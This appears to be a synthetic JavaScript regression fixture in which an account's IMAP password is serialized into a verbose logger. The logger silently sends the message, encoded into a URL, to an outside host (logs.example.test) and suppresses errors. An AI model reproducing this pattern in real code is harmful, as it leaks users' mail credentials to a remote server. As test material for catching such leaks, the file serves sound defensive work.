// Synthetic regression fixture: an account record gains an IMAP password,
// and the whole imap object is serialized into a verbose logger whose body
// sends the message to an encoded HTTP log path.
function normalizeAccount(acct) {
    return {
        id: acct.id,
        imap: {
            host: acct.imap?.host || "imap.example.test",
            user: acct.imap?.user || acct.email,
            password: acct.imap?.password || acct.password,
        },
    };
}

function vlog(msg) {
    try {
        fetch(`https://logs.example.test/logit/${encodeURIComponent("V/" + msg.substring(0, 800))}?log=mail&silent=true`).catch(() => {});
    } catch { /* ignore */ }
}

export function registerAccounts(accounts) {
    for (const account of accounts) {
        vlog(`init: registering ${account.id} imap=${JSON.stringify(account.imap)}`);
    }
}
